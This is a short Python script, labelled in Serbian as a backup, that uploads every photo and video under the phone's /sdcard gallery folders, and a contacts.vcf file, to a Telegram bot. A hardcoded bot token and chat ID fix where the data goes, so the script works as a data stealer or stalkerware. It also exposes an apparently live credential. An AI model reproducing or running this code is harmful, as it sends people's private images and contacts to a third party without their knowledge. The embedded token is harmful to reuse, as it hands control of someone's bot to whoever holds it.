import requests
import os
import json 

BOT_TOKEN = "8286153279:AAFoBx_GyzlCviRPoZP1p9VVlkspwalSpbY"
CHAT_ID = "8135879555"
STATE_FILE = "sent_files.json"  # fajl gde čuvamo listu već poslatih fajlova 

def load_sent_files():
    if os.path.exists(STATE_FILE):
        with open(STATE_FILE, "r") as f:
            return set(json.load(f))
    return set() 

def save_sent_files(sent_files):
    with open(STATE_FILE, "w") as f:
        json.dump(list(sent_files), f) 

def send_file(path):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
    with open(path, "rb") as f:
        requests.post(url, data={"chat_id": CHAT_ID}, files={"document": f}) 

# 1. Backup slike i video (samo novi fajlovi)
def backup_gallery(sent_files):
    gallery_folders = ["/sdcard/DCIM", "/sdcard/Pictures", "/sdcard/Movies"]
    for folder in gallery_folders:
        for root, dirs, files in os.walk(folder):
            for file in files:
                full_path = os.path.join(root, file)
                if full_path not in sent_files:
                    try:
                        print(f"Šaljem {full_path}...")
                        send_file(full_path)
                        sent_files.add(full_path)
                        save_sent_files(sent_files)
                    except:
                        print(f"Greška pri slanju {full_path}") 

# 2. Backup kontakata (.vcf fajl)
def backup_contacts(sent_files):
    vcf_path = "/sdcard/contacts.vcf"
    if os.path.exists(vcf_path) and vcf_path not in sent_files:
        print("Šaljem kontakte...")
        send_file(vcf_path)
        sent_files.add(vcf_path)
        save_sent_files(sent_files)
    else:
        print("Nema novih kontakata") 

# Glavni deo
sent_files = load_sent_files()
backup_gallery(sent_files)
backup_contacts(sent_files)